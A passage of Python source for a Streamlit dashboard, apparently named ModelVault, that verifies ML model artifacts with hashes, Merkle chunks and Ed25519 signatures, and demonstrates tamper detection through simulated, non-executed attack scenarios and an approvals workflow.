    if key not in st.session_state or st.session_state[key] not in options:
        st.session_state[key] = options[min(default_idx, len(options) - 1)]
    return st.selectbox(label, options, key=key, format_func=fmt or (lambda x: x), **kw)

def fig_layout(fig, height=260):
    fig.update_layout(template="plotly_dark", height=height,
                      paper_bgcolor="rgba(0,0,0,0)", plot_bgcolor="rgba(0,0,0,0)",
                      font=dict(color="#cfe0f5", size=11),
                      margin=dict(l=10, r=10, t=34, b=10))
    return fig

def show_fig(fig, **kw):
    st.plotly_chart(fig, use_container_width=True,
                    config={"displayModeBar": False}, **kw)

def identicon_fig(sha, height=225):
    vals, cur = bytearray(), bytes.fromhex(sha)
    while len(vals) < 256:
        cur = hashlib.sha256(cur).digest()
        vals.extend(cur)
    z = np.frombuffer(bytes(vals[:256]), dtype=np.uint8).reshape(16, 16).astype(float)
    fig = go.Figure(go.Heatmap(z=z, colorscale=[[0, "#0c2036"], [0.5, "#155e75"], [1, "#3fd6dc"]],
                               showscale=False, xgap=2, ygap=2, hoverinfo="skip"))
    fig.update_layout(height=height, margin=dict(l=0, r=0, t=0, b=0),
                      paper_bgcolor="rgba(0,0,0,0)", plot_bgcolor="rgba(0,0,0,0)",
                      xaxis=dict(visible=False), yaxis=dict(visible=False, autorange="reversed"))
    return fig

def diff_fig(chunks, changed, height=250):
    n = len(chunks)
    cols = 16
    rows = max(1, math.ceil(n / cols))
    cs = set(changed)
    z = np.full(rows * cols, np.nan)
    for i in range(n):
        z[i] = 1.0 if i in cs else 0.0
    z = z.reshape(rows, cols)
    text = [[(f"chunk {r*cols+c} · {chunks[r*cols+c][:8]}" if r * cols + c < n else "")
             for c in range(cols)] for r in range(rows)]
    fig = go.Figure(go.Heatmap(z=z, zmin=0, zmax=1,
                               colorscale=[[0, "#14304d"], [1, "#ff4d6d"]],
                               showscale=False, xgap=2, ygap=2, text=text, hoverinfo="text"))
    fig.update_layout(height=height, margin=dict(l=0, r=0, t=0, b=0),
                      paper_bgcolor="rgba(0,0,0,0)", plot_bgcolor="rgba(0,0,0,0)",
                      xaxis=dict(visible=False), yaxis=dict(visible=False, autorange="reversed"))
    return fig

def gauge_fig(pct):
    fig = go.Figure(go.Indicator(
        mode="gauge+number", value=pct,
        number={"suffix": "%", "font": {"color": "#eaf2ff"}},
        title={"text": "Digest avalanche", "font": {"color": "#9db7d8", "size": 13}},
        gauge={"axis": {"range": [0, 100], "tickcolor": "#9db7d8"},
               "bar": {"color": "#3fd6dc"}, "bgcolor": "rgba(0,0,0,0)", "borderwidth": 0,
               "steps": [{"range": [0, 40], "color": "#14304d"},
                         {"range": [40, 60], "color": "#1f5f7a"},
                         {"range": [60, 100], "color": "#14304d"}]}))
    fig.update_layout(height=225, margin=dict(l=20, r=20, t=40, b=10),
                      paper_bgcolor="rgba(0,0,0,0)", font=dict(color="#cfe0f5"))
    return fig

def checks_table(checks):
    df = pd.DataFrame([{"Check": ("✅ " if c["ok"] else "❌ ") + c["check"],
                        "Result": c["detail"]} for c in checks])
    st.table(df)

def alert_card(a, show_target=True):
    color = SEV_COLOR.get(a["severity"], "#ffd166")
    target = f" · <span style='color:#9db7d8'>{a['version_id']}</span>" if show_target else ""
    st.markdown(
        f'<div class="mv-alert" style="border-left-color:{color}">'
        f'<b style="color:{color}">{a["severity"].upper()}</b> '
        f'<b style="color:#eef5ff">{a["kind"]}</b>{target}<br>'
        f'<span style="color:#c9d9ef;font-size:13px">{a["message"]}</span><br>'
        f'<span style="color:#8fa9c9;font-size:11px">{a["ts"]} · state: {a["state"]}</span></div>',
        unsafe_allow_html=True)

def nid(s):
    return re.sub(r"\W", "_", s)

def lineage_dot(vids):
    lines = ["digraph G {", '  bgcolor="transparent"; rankdir=LR;',
             '  node [shape=box style="rounded,filled" fontname="Helvetica" fontsize=10 fontcolor="#08131f"];',
             '  edge [color="#4a6f9e" fontcolor="#9db7d8" fontsize=9];']
    seen_ds, seen_pub = set(), set()
    for vid in vids:
        v = q1("SELECT * FROM versions WHERE id=?", (vid,))
        if not v:
            continue
        m = q1("SELECT name FROM models WHERE id=?", (v["model_id"],))
        _, color = STATUS_META.get(v["last_status"], ("", "#8fa9c9"))
        lines.append(f'  {nid(vid)} [label="{m["name"]}\\n{v["version"]}", fillcolor="{color}"];')
        man = json.loads(v["manifest"])
        ds = man.get("dataset")
        if ds and ds != "—":
            if ds not in seen_ds:
                lines.append(f'  ds_{nid(ds)} [label="{ds}", shape=cylinder fillcolor="#27436b" fontcolor="#dbe8fa"];')
                seen_ds.add(ds)
            lines.append(f'  ds_{nid(ds)} -> {nid(vid)} [label="trained_on" style=dotted];')
        if v["parent_id"]:
            pv = q1("SELECT * FROM versions WHERE id=?", (v["parent_id"],))
            if pv and pv["id"] not in vids:
                pm = q1("SELECT name FROM models WHERE id=?", (pv["model_id"],))
                _, pc = STATUS_META.get(pv["last_status"], ("", "#8fa9c9"))
                lines.append(f'  {nid(pv["id"])} [label="{pm["name"]}\\n{pv["version"]}", fillcolor="{pc}"];')
            lines.append(f'  {nid(v["parent_id"])} -> {nid(vid)} [label="derived_from" color="#2dd4bf"];')
        if v["signer_id"]:
            p = q1("SELECT * FROM publishers WHERE id=?", (v["signer_id"],))
            if p and p["id"] not in seen_pub:
                pc = "#f5c542" if p["trusted"] else "#ff6b6b"
                lines.append(f'  pub_{nid(p["id"])} [label="{p["name"]}", shape=diamond fillcolor="{pc}"];')
                seen_pub.add(p["id"])
            ec = "#f5c542" if p and p["trusted"] else "#ff6b6b"
            lines.append(f'  pub_{nid(v["signer_id"])} -> {nid(vid)} [label="signed_by" style=dashed color="{ec}"];')
    lines.append("}")
    return "\n".join(lines)

# ============================== live simulation =============================

SCENARIOS = {
    "one_byte": {"label": "🕵️ One-byte tamper → detection → quarantine → restore",
                 "target": "resnet@1.2.0", "expected": 9},
    "corrupt": {"label": "🧨 Corrupted download (truncated container)",
                "target": "resnet@1.2.0", "expected": 8},
    "missing_sig": {"label": "✍️ Signature stripped from a release",
                    "target": "resnet@1.2.0", "expected": 8},
    "malicious": {"label": "☠️ Malicious pickle-opcode injection (never executed)",
                  "target": "resnet@1.2.0", "expected": 8},
    "valid": {"label": "✅ Valid signed release — full verification happy path",
              "target": "bert@2.1.0", "expected": 7},
}
SPEEDS = {"Cinematic": 0.5, "Fast": 0.12, "Instant": 0.0}

def run_scenario(key, speed):
    spec = SCENARIOS[key]
    vid = spec["target"]
    v = q1("SELECT * FROM versions WHERE id=?", (vid,))
    snap_attack, snap_approval = v["attack"], v["approval"]
    steps, res = [], {"scenario": spec["label"], "target": vid, "anchor": v["sha256"],
                      "after_sha": None, "bits": 0, "changed": [], "checks": [],
                      "status": None, "size_delta": 0, "offset": None,
                      "byte_old": None, "byte_new": None, "hits": [],
                      "chunks": json.loads(v["chunks"]), "sig_state": None}
    with st.status(f"🎬 Running live simulation — {spec['label']}", expanded=True) as box:
        prog = st.progress(0)
        def step(msg, ok=True):
            steps.append({"#": len(steps) + 1, "Time": datetime.now().strftime("%H:%M:%S"),
                          "Step": msg, "Result": "✅" if ok else "🚨"})
            st.write(("✅ " if ok else "🚨 ") + msg)
            prog.progress(min(100, int(len(steps) / spec["expected"] * 100)))
            if speed:
                time.sleep(speed)
        step(f"📥 Loading signed artifact `{vid}` from the vault (bytes only — never executed)")
        pre = verify_version(vid, persist=True, do_audit=False)
        step(f"🧬 Anchored SHA-256 fingerprint `{short(pre['anchor'], 20)}`")
        if key == "valid":
            step(f"🔐 Ed25519 release signature: **{pre['sig_state'].upper()}** under {pre['signer']['name']}")
            step("🕸️ Provenance chain verified — parent fingerprint links intact")
            step(f"📈 Anomaly engine score {pre['anom']['score']}/100 — within trusted baseline")
            step(f"🧮 Merkle root matches across {len(pre['chunks_cur'])} chunks")
            res.update(status=pre["status"], checks=pre["checks"],
                       sig_state=pre["sig_state"], after_sha=pre["sha"])
            step("✅ VERIFIED — release eligible for deployment approval")
        else:
            step(f"🔐 Pre-attack verification: signature {pre['sig_state'].upper()}, status {pre['status']}")
            if key == "one_byte":
                off = len(v["blob"]) // 2
                old = v["blob"][off]
                ex("UPDATE versions SET attack=? WHERE id=?",
                   (json.dumps({"type": "bitflip", "offset": off}), vid))
                res.update(offset=off, byte_old=old, byte_new=old ^ 1)
                step(f"🕵️ Red-team flips 1 byte at offset {off:,} "
                     f"(0x{old:02x} → 0x{old ^ 1:02x})", ok=False)
            elif key == "corrupt":
                ex("UPDATE versions SET attack=? WHERE id=?",
                   (json.dumps({"type": "truncate", "fraction": 0.25}), vid))
                step("🌐 Simulating corrupted download — last 25% of container lost", ok=False)
            elif key == "missing_sig":
                ex("UPDATE versions SET attack=? WHERE id=?",
                   (json.dumps({"type": "strip_signature"}), vid))
                step("✂️ Attacker strips the Ed25519 release signature", ok=False)
            elif key == "malicious":
                ex("UPDATE versions SET attack=? WHERE id=?",
                   (json.dumps({"type": "opcode_injection"}), vid))
                step("☠️ Injecting simulated pickle RCE opcodes (pattern-scanned, NEVER executed)", ok=False)
            post = verify_version(vid, persist=True, do_audit=False)
            res.update(status=post["status"], checks=post["checks"], after_sha=post["sha"],
                       bits=post["bits"], changed=post["changed"],
                       size_delta=post["size_cur"] - len(v["blob"]),
                       hits=post["hits"], sig_state=post["sig_state"])
            if post["sha"] != post["anchor"]:
                step(f"🧮 Recomputed fingerprint `{short(post['sha'], 20)}` — **MISMATCH**", ok=False)
            step(f"🚨 Integrity engine verdict: **{post['status']}** → alert raised"
                 + (" + artifact QUARANTINED + approval blocked" if post["status"] in QUARANTINE else " + deployment gate blocked"), ok=False)
            if post["changed"]:
                step(f"📊 Merkle diff: {len(post['changed'])} chunk(s) changed · "
                     f"digest avalanche {post['bits']}/256 bits", ok=False)
            ex("UPDATE versions SET attack=? WHERE id=?", (snap_attack, vid))
            final = verify_version(vid, persist=True, do_audit=False)
            ex("UPDATE versions SET approval=? WHERE id=?", (snap_approval, vid))
            step("🧯 Restoring pristine artifact from immutable vault anchor")
            step(f"✅ Re-verification: **{final['status']}** — incident resolved, release unblocked")
        prog.progress(100)
        box.update(label=f"🎬 Simulation complete — {spec['label']}", state="complete")
    audit("sim.run", vid, f"scenario={key} verdict={res['status']}")
    res["steps"] = steps
    res["ts"] = now_iso()
    return res

def render_sim_results(res):
    status = res["status"] or "VERIFIED"
    emoji, _ = STATUS_META.get(status, ("", ""))
    if status == "VERIFIED":
        st.success(f"{emoji} Final verdict: **{status}** — cryptographic chain of trust intact.")
    elif status == "UNSIGNED":
        st.warning(f"{emoji} Attack verdict: **{status}** — deployment policy requires a signature. (Restored afterwards.)")
    else:
        st.error(f"{emoji} Attack verdict: **{status}** — detected, alerted, quarantined. (Restored afterwards.)")
    c1, c2 = st.columns(2)
    with c1:
        st.caption("Vault anchor fingerprint (SHA-256)")
        st.code(res["anchor"], language=None)
    with c2:
        st.caption("Observed fingerprint during attack")
        st.code(res["after_sha"] or res["anchor"], language=None)
    if res["after_sha"] and res["after_sha"] != res["anchor"]:
        m1, m2, m3 = st.columns(3)
        m1.metric("Digest avalanche", f"{res['bits']}/256 bits")
        m2.metric("Merkle chunks changed", len(res["changed"]))
        m3.metric("Size Δ", f"{res['size_delta']:+,} B")
        g1, g2 = st.columns([1, 1.4])
        with g1:
            show_fig(gauge_fig(round(res["bits"] / 256 * 100, 1)))
        with g2:
            st.caption("Merkle chunk map — red = altered chunk(s)")
            show_fig(diff_fig(res["chunks"], res["changed"]))
        if res["offset"] is not None:
            st.caption(f"🎯 Single byte changed at offset {res['offset']:,}: "
                       f"0x{res['byte_old']:02x} → 0x{res['byte_new']:02x}. "
                       "One byte flips ~50% of digest bits — the avalanche effect makes tampering unmistakable.")
    if res["hits"]:
        st.caption("Malware indicators (byte-pattern scan — nothing was executed):")
        st.table(pd.DataFrame([{"Indicator": h["label"], "Offset": h["offset"]} for h in res["hits"]]))
    with st.expander("🧾 Verification checks captured during simulation"):
        checks_table(res["checks"])
    st.caption("Step timeline")
    st.dataframe(pd.DataFrame(res["steps"]), hide_index=True, use_container_width=True)
    incident = {k: res[k] for k in ("scenario", "target", "ts", "anchor", "after_sha",
                                    "bits", "changed", "status", "size_delta", "offset")}
    incident["failed_checks"] = [c for c in res["checks"] if not c["ok"]]
    st.download_button("⬇️ Download incident report (JSON)",
                       json.dumps(incident, indent=2),
                       file_name=f"modelvault_incident_{res['target'].replace('@','_')}.json",
                       mime="application/json")

def page_simulation():
    st.subheader("🎬 Live Attack Simulation")
    st.caption("Auto-plays on load — screen-record this tab for your demo video. "
               "The vault is always restored to a pristine state afterwards.")
    c1, c2, c3, c4 = st.columns([2.2, 1, 0.9, 0.9])
    with c1:
        key = st.selectbox("Scenario", list(SCENARIOS.keys()),
                           format_func=lambda k: SCENARIOS[k]["label"], key="sim_scenario")
    with c2:
        speed_label = st.selectbox("Speed", list(SPEEDS.keys()), key="sim_speed")
    with c3:
        st.write("")
        replay = st.button("🔁 Replay", use_container_width=True)
    with c4:
        st.write("")
        instant = st.button("⚡ Instant", use_container_width=True)
    if replay or instant:
        st.session_state.pop(f"sim_done_{key}", None)
        st.session_state.pop(f"simres_{key}", None)
        if instant:
            st.session_state["sim_override_speed"] = 0.0
        st.rerun()
    if not st.session_state.get(f"sim_done_{key}"):
        speed = st.session_state.pop("sim_override_speed", SPEEDS[speed_label])
        res = run_scenario(key, speed)
        st.session_state[f"simres_{key}"] = res
        st.session_state[f"sim_done_{key}"] = True
    render_sim_results(st.session_state[f"simres_{key}"])

# ================================ overview ==================================

def page_overview():
    versions = qall("SELECT v.*, m.name FROM versions v JOIN models m ON m.id=v.model_id")
    alerts_open = qall("SELECT * FROM alerts WHERE state='open' ORDER BY id DESC")
    total = len(versions)
    verified = sum(1 for v in versions if v["last_status"] == "VERIFIED")
    quar = sum(1 for v in versions if v["quarantined"])
    approved = sum(1 for v in versions if v["approval"] == "approved")
    pubs = qall("SELECT * FROM publishers")
    cols = st.columns(6)
    kpi(cols[0], total, "Artifacts", "#3fd6dc")
    kpi(cols[1], f"{verified/total*100:.0f}%", "Verified", "#2ee6a8")
    kpi(cols[2], len(alerts_open), "Open alerts", "#ff4d6d")
    kpi(cols[3], quar, "Quarantined", "#ff9f43")
    kpi(cols[4], approved, "Approved deploys", "#f5c542")
    kpi(cols[5], f"{sum(p['trusted'] for p in pubs)}/{len(pubs)}", "Trusted publishers", "#6ec1ff")
    st.write("")
    c1, c2, c3 = st.columns(3)
    with c1:
        counts = pd.DataFrame([{"status": s, "n": sum(1 for v in versions if v["last_status"] == s)}
                               for s in STATUS_META if any(v["last_status"] == s for v in versions)])
        fig = px.pie(counts, names="status", values="n", hole=0.62, color="status",
                     color_discrete_map={s: STATUS_META[s][1] for s in STATUS_META})
        fig.update_traces(textinfo="label+value", textfont_size=10)
        fig = fig_layout(fig, 270)
        fig.update_layout(showlegend=False, title="Integrity status mix",
                          annotations=[dict(text=f"{total}<br>models", showarrow=False,
                                            font=dict(color="#eaf2ff", size=15))])
        show_fig(fig)
    with c2:
        fws = sorted({v["framework"] for v in versions})
        ok = [sum(1 for v in versions if v["framework"] == f and v["last_status"] == "VERIFIED") for f in fws]
        bad = [sum(1 for v in versions if v["framework"] == f and v["last_status"] != "VERIFIED") for f in fws]
        fig = go.Figure([go.Bar(name="verified", x=fws, y=ok, marker_color="#2dd4bf"),
                         go.Bar(name="attention", x=fws, y=bad, marker_color="#ff4d6d")])
        fig.update_layout(barmode="stack", title="Artifacts by framework",
                          legend=dict(orientation="h", y=1.12))
        show_fig(fig_layout(fig, 270))
    with c3:
        top = sorted(versions, key=lambda v: -(v["anomaly"] or 0))[:7]
        fig = go.Figure(go.Bar(
            x=[f"{v['name'].split('-')[0]}·{v['version']}" for v in top],
            y=[v["anomaly"] for v in top],
            marker_color=["#ff4d6d" if (v["anomaly"] or 0) >= 50 else "#3fd6dc" for v in top]))
        fig.update_layout(title="Anomaly engine scores", yaxis=dict(range=[0, 100]))
        show_fig(fig_layout(fig, 270))
    st.markdown("#### 📦 Model registry")
    df = pd.DataFrame([{
        "Model": v["name"], "Version": v["version"], "Framework": v["framework"],
        "Size": fmt_kb(v["size"]), "SHA-256": short(v["sha256"], 14),
        "Sig": "🔏" if v["signature"] else "—",
        "Integrity": STATUS_META.get(v["last_status"], ("", ""))[0] + " " + str(v["last_status"]),
        "Approval": APPROVAL_META.get(v["approval"], v["approval"]),
        "Anomaly": int(v["anomaly"] or 0), "Quarantine": "🚧" if v["quarantined"] else "",
    } for v in versions])
    st.dataframe(df, hide_index=True, use_container_width=True, height=430)
    j1, j2 = st.columns([3, 1])
    with j1:
        vids = [f"{v['name']} · {v['version']}" for v in versions]
        pick = st.selectbox("Quick inspect", vids, key="ov_pick")
    with j2:
        st.write("")
        if st.button("🔬 Open in Inspector", use_container_width=True):
            v = versions[vids.index(pick)]
            st.session_state.insp_model = v["model_id"]
            st.session_state.insp_ver = v["id"]
            st.session_state.nav = "🔬 Artifact Inspector"
            st.rerun()
    st.markdown("#### 🚨 Open alerts")
    if not alerts_open:
        st.success("No open alerts — vault is clean.")
    for a in alerts_open[:5]:
        alert_card(a)
    if st.button("✅ Go to Approvals & Alerts"):
        st.session_state.nav = "✅ Approvals & Alerts"
        st.rerun()
    with st.expander("📜 Recent audit activity"):
        rows = qall("SELECT id, ts, actor, action, target FROM audit ORDER BY id DESC LIMIT 8")
        st.dataframe(pd.DataFrame(rows), hide_index=True, use_container_width=True)

# ================================ inspector =================================

def page_inspector():
    st.subheader("🔬 Artifact Inspector")
    models = qall("SELECT * FROM models ORDER BY name")
    c1, c2 = st.columns([2, 1])
    with c1:
        mid = select_opts("Model", [m["id"] for m in models], "insp_model",
                          fmt=lambda i: next(m["name"] for m in models if m["id"] == i))
    vers = qall("SELECT * FROM versions WHERE model_id=? ORDER BY created", (mid,))
    with c2:
        vid = select_opts("Version", [v["id"] for v in vers], "insp_ver",
                          default_idx=len(vers) - 1, fmt=lambda i: i.split("@")[1])
    res = verify_version(vid, persist=False)
    v = res["v"]
    st.markdown(badge(res["status"]) + approval_badge(res["approval"])
                + (badge("QUARANTINED") if v["quarantined"] else "")
                + (f'<span class="mv-badge" style="background:#d63aff22;color:#d63aff;border:1px solid #d63aff66">⚔️ attack active: {res["attack"]["type"]}</span>' if res["attack"] else ""),
                unsafe_allow_html=True)
    c1, c2, c3 = st.columns([1, 1.1, 1.2])
    with c1:
        st.caption("Cryptographic fingerprint (visual identicon)")
        show_fig(identicon_fig(res["anchor"]))
        st.code(res["anchor"], language=None)
        st.caption(f"Size {fmt_kb(res['size_cur'])} · entropy {res['entropy']:.3f} · "
                   f"{len(res['chunks_cur'])} Merkle chunks")
    with c2:
        st.caption("Artifact metadata")
        man = res["manifest"]
        meta = pd.DataFrame([
            {"Field": k, "Value": str(man.get(k, "—"))}
            for k in ("model", "version", "framework", "task", "dataset",
                      "training_run", "transform", "created", "toolchain")])
        st.table(meta)
        st.caption(f"Parent: {v['parent_id'] or '— (root artifact)'}")
    with c3:
        st.caption("Release signature (Ed25519)")
        if res["signer"]:
            trust = "✅ trusted" if res["signer"]["trusted"] else "🚫 UNTRUSTED"
            st.markdown(f"**{res['signer']['name']}** · {trust}")
            st.caption("Publisher public key")
            st.code(res["signer"]["pub_hex"], language=None)
        if v["signature"]:
            st.caption("Detached signature over canonical manifest")
            st.code(v["signature"], language=None)
        else:
            st.warning("No signature attached to this release.")
        if st.button("🧪 Run full verification (records audit)", use_container_width=True):
            r = verify_version(vid, persist=True, do_audit=True)
            st.toast(f"{STATUS_META[r['status']][0]} {r['status']}")
            st.rerun()
    st.markdown("#### Verification checks")
    checks_table(res["checks"])
    if res["changed"]:
        st.markdown("#### 🧮 Merkle chunk diff vs vault anchor")
        m1, m2 = st.columns(2)
        m1.metric("Changed chunks", len(res["changed"]))
        m2.metric("Digest avalanche", f"{res['bits']}/256 bits")
        show_fig(diff_fig(res["anchor_chunks"], res["changed"]))
    with st.expander("📄 Signed manifest (canonical JSON)"):
        st.json(res["manifest"])
    st.markdown("#### 🕰️ Version history")
    hist = pd.DataFrame([{
        "Version": x["version"], "Created": x["created"], "Size": fmt_kb(x["size"]),
        "SHA-256": short(x["sha256"], 14),
        "Integrity": STATUS_META.get(x["last_status"], ("", ""))[0] + " " + str(x["last_status"]),
        "Approval": APPROVAL_META.get(x["approval"], x["approval"]),
    } for x in vers])
    st.dataframe(hist, hide_index=True, use_container_width=True)
    st.markdown("#### 🕸️ Lineage & provenance chain")
    st.graphviz_chart(lineage_dot([x["id"] for x in vers]), use_container_width=True)
    with st.expander("🆚 Compare two versions"):
        other = st.selectbox("Compare against", [x["id"] for x in vers if x["id"] != vid] or ["—"],
                             format_func=lambda i: i.split("@")[1] if "@" in i else i)
        if other != "—":
            b = verify_version(other, persist=False)
            n = max(len(res["chunks_cur"]), len(b["chunks_cur"]))
            changed = [i for i in range(n)
                       if i >= len(res["chunks_cur"]) or i >= len(b["chunks_cur"])
                       or res["chunks_cur"][i] != b["chunks_cur"][i]]
            m1, m2, m3 = st.columns(3)
            m1.metric("Chunks differing", f"{len(changed)}/{n}")
            m2.metric("Digest bit distance", f"{bit_diff(res['sha'], b['sha'])}/256")
            m3.metric("Size Δ", f"{res['size_cur'] - b['size_cur']:+,} B")
            show_fig(diff_fig(res["chunks_cur"], changed))
            fields = sorted(set(res["manifest"]) | set(b["manifest"]))
            diffs = [{"Field": f, "This version": str(res["manifest"].get(f, "—")),
                      "Other version": str(b["manifest"].get(f, "—"))}
                     for f in fields if res["manifest"].get(f) != b["manifest"].get(f)]
            st.dataframe(pd.DataFrame(diffs), hide_index=True, use_container_width=True)
    if res["approval"] in ("not_requested", "rejected"):
        ok = can("request") and res["status"] == "VERIFIED"
        if st.button("🚀 Request deployment approval", disabled=not ok,
                     help=None if ok else "Requires release engineer role and VERIFIED status"):
            set_approval(vid, "pending")
            audit("approval.request", vid, "deployment requested")
            st.toast("⏳ Deployment approval requested")
            st.rerun()

# ================================ attack lab ================================

def page_attack():
    st.subheader("⚔️ Attack Lab — red-team the vault")
    st.caption("Simulated attacks mutate stored bytes only. Nothing is ever executed. "
               "Every attack is audited and reversible via the immutable vault anchor.")
    versions = qall("SELECT v.*, m.name FROM versions v JOIN models m ON m.id=v.model_id")
    label = lambda v: f"{v['name']} · {v['version']} — {v['last_status']}"
    target = st.selectbox("Target artifact", versions, format_func=label, key="atk_target")
    atk_label = st.selectbox("Attack type", list(ATTACKS.keys()), key="atk_type")
    atk = ATTACKS[atk_label]
    params = {"type": atk}
    if atk in ("bitflip", "zero_block", "weight_splice"):
        params["offset"] = st.slider("Byte offset", 0, target["size"] - 1,
                                     target["size"] // 2, key="atk_offset")
    if atk == "truncate":
        params["fraction"] = st.slider("Truncate last % of file", 5, 60, 25, key="atk_frac") / 100
    if atk == "weight_splice":
        donors = [v for v in versions if v["id"] != target["id"]]
        d = st.selectbox("Donor artifact", donors, format_func=label, key="atk_donor")
        params["donor"] = d["id"]
    if target["attack"]:
        st.warning(f"⚔️ Attack already active on this artifact: `{json.loads(target['attack'])['type']}`")
    c1, c2 = st.columns(2)
    with c1:
        run = st.button("💥 Execute attack", type="primary", disabled=not can("attack"),
                        help=None if can("attack") else "Requires release engineer / admin role",
                        use_container_width=True)
    with c2:
        rst = st.button("🧯 Restore pristine artifact", disabled=not can("restore"),
                        use_container_width=True)
    if rst:
        r = restore_version(target["id"])
        st.toast(f"✅ Restored — {r['status']}")
        st.rerun()
    if run:
        ex("UPDATE versions SET attack=? WHERE id=?", (json.dumps(params), target["id"]))
        audit("attack.execute", target["id"], f"type={atk} params={json.dumps(params)}")
        res = verify_version(target["id"], persist=True, do_audit=False)
        emoji, _ = STATUS_META[res["status"]]
        st.error(f"{emoji} **INTEGRITY VERDICT: {res['status']}** — {target['name']} {target['version']}")
        m1, m2, m3 = st.columns(3)
        m1.metric("Digest avalanche", f"{res['bits']}/256 bits")
        m2.metric("Merkle chunks changed", len(res["changed"]))
        m3.metric("Size Δ", f"{res['size_cur'] - target['size']:+,} B")
        h1, h2 = st.columns(2)
        with h1:
            st.caption("Vault anchor")
            st.code(res["anchor"], language=None)
        with h2:
            st.caption("Observed after attack")
            st.code(res["sha"], language=None)
        if res["changed"]:
            show_fig(diff_fig(res["anchor_chunks"], res["changed"]))
        checks_table(res["checks"])
        if res["status"] in QUARANTINE:
            st.warning("🚧 Artifact quarantined · deployment approval blocked · CRITICAL alert raised.")
        st.toast(f"{emoji} {res['status']} — see Approvals & Alerts")
    st.markdown("#### 🚧 Currently attacked artifacts")
    attacked = [v for v in versions if v["attack"]]
    if not attacked:
        st.success("All artifacts pristine.")
    for v in attacked:
        c1, c2 = st.columns([4, 1])
        c1.markdown(f"**{v['name']} · {v['version']}** — `{json.loads(v['attack'])['type']}` "
                    + badge(v["last_status"]), unsafe_allow_html=True)
        if c2.button("🧯 Restore", key=f"rst_{v['id']}", disabled=not can("restore")):
            restore_version(v["id"])
            st.toast("✅ Restored & re-verified")
            st.rerun()
    if can("reset") and st.button("🧹 Restore ALL artifacts"):
        for v in attacked:
            restore_version(v["id"])
        st.toast("✅ Vault fully restored")
        st.rerun()

# ================================= register =================================

def page_register():
    st.subheader("📤 Register Artifact")
    st.caption("Uploads are fingerprinted and pattern-scanned as raw bytes — never loaded, "
               "unpickled, or executed. Max 25 MB.")
    mode = st.radio("Source", ["Upload artifact", "Generate synthetic"], horizontal=True)
    c1, c2, c3 = st.columns(3)
    name = c1.text_input("Model name", "custom-vision-model")
    ver = c2.text_input("Version", "1.0.0")
    task = c3.selectbox("Task", ["image-classification", "text-embedding", "fraud-detection",
                                 "speech-recognition", "recommendation", "other"])
    pubs = qall("SELECT * FROM publishers")
    c4, c5 = st.columns(2)
    signer_id = c4.selectbox("Signing publisher", [p["id"] for p in pubs],
                             format_func=lambda i: next(
                                 f"{p['name']}{'' if p['trusted'] else ' (UNTRUSTED)'}"
                                 for p in pubs if p["id"] == i))
    do_sign = c5.checkbox("Sign release (Ed25519)", value=can("sign"), disabled=not can("sign"),
                          help=None if can("sign") else "Requires release engineer / admin role")
    blob, fw, ext = None, None, None
    if mode == "Upload artifact":
        up = st.file_uploader("Model file", type=["pt", "pth", "onnx", "h5", "pb", "bin"])
        if up is not None:
            if up.size > 25 * 1024 * 1024:
                st.error("File exceeds 25 MB demo cap.")
            else:
                blob = up.read()
                fw, ext = guess_framework(blob, up.name)
                hits = scan_suspicious(blob)
                st.info(f"Detected container: **{fw}** · {fmt_kb(len(blob))} · "
                        f"entropy {byte_entropy(blob):.3f} · "
                        f"{'🚨 ' + str(len(hits)) + ' suspicious pattern(s)!' if hits else '✅ no dangerous patterns'}")
    else:
        c6, c7 = st.columns(2)
        fw_label = c6.selectbox("Framework", ["PyTorch (.pt)", "ONNX (.onnx)",
                                              "TensorFlow Keras (.h5)", "TensorFlow SavedModel (.pb)"])
        size_kb = c7.slider("Artifact size (KB)", 256, 3072, 768, step=64)
        fw, ext = {"PyTorch (.pt)": ("PyTorch", "pt"), "ONNX (.onnx)": ("ONNX", "onnx"),
                   "TensorFlow Keras (.h5)": ("TensorFlow", "h5"),
                   "TensorFlow SavedModel (.pb)": ("TensorFlow", "pb")}[fw_label]
        if st.button("🎲 Preview synthetic build"):
            st.session_state["gen_preview"] = (name, ver, fw, ext, size_kb)
        blob = build_artifact(fw, ext, f"{name}-{ver}", size_kb)
        st.caption(f"Synthetic {fw} container ready · {fmt_kb(len(blob))} · deterministic seed")
    if st.button("🔐 Register in vault", type="primary", disabled=not can("register"),
                 help=None if can("register") else "Requires release engineer / admin role"):
        if blob is None:
            st.error("Provide an artifact first.")
        else:
            mid = slug(name)
            vid = f"{mid}@{ver}"
            if q1("SELECT id FROM versions WHERE id=?", (vid,)):
                st.error(f"Version {vid} already exists — bump the version.")
            else:
                sha = sha256_hex(blob)
                chs = chunk_hashes(blob)
                mr = merkle_root(chs)
                created = now_iso()
                manifest = {"artifact_id": vid, "model": name, "version": ver,
                            "framework": fw, "task": task, "size": len(blob),
                            "sha256": sha, "merkle_root": mr, "created": created,
                            "publisher": signer_id if do_sign else None,
                            "dataset": "user-supplied", "training_run": "ext-upload",
                            "parent_sha": None, "transform": "ingest",
                            "toolchain": "ModelVault Ingest 1.0"}
                sig = sign_manifest(signer_id, manifest) if do_sign else None
                if not q1("SELECT id FROM models WHERE id=?", (mid,)):
                    ex("INSERT INTO models VALUES(?,?,?,?,?,?,?)",
                       (mid, name, fw, task, signer_id, "User-registered artifact", created))
                ex("INSERT INTO versions(id,model_id,version,framework,size,blob,sha256,"
                   "merkle_root,chunks,manifest,signature,signer_id,parent_id,created,approval,"
                   "approved_by,approved_at,quarantined,attack,last_status,last_verified,anomaly) "
                   "VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,'not_requested',NULL,NULL,0,NULL,'PENDING',NULL,0)",
                   (vid, mid, ver, fw, len(blob), blob, sha, mr, json.dumps(chs),
                    json.dumps(manifest, sort_keys=True), sig,
                    signer_id if do_sign else None, None, created))
                audit("artifact.register", vid, f"sha256={sha[:12]}… signed={do_sign}")
                if do_sign:
                    audit("artifact.sign", vid, f"Ed25519 by {signer_id}")
                res = verify_version(vid, persist=True, do_audit=False)
                st.toast(f"{STATUS_META[res['status']][0]} Registered — {res['status']}")
                st.markdown(badge(res["status"]), unsafe_allow_html=True)
                st.code(sha, language=None)
                if st.button("🔬 Open in Inspector"):
                    st.session_state.insp_model = mid
                    st.session_state.insp_ver = vid
                    st.session_state.nav = "🔬 Artifact Inspector"
                    st.rerun()

# ============================ approvals & alerts ============================

def page_approvals():
    st.subheader("✅ Deployment Approvals & 🚨 Alerts")
    left, right = st.columns([1.2, 1])
    with left:
        st.markdown("#### ⏳ Pending deployment requests")
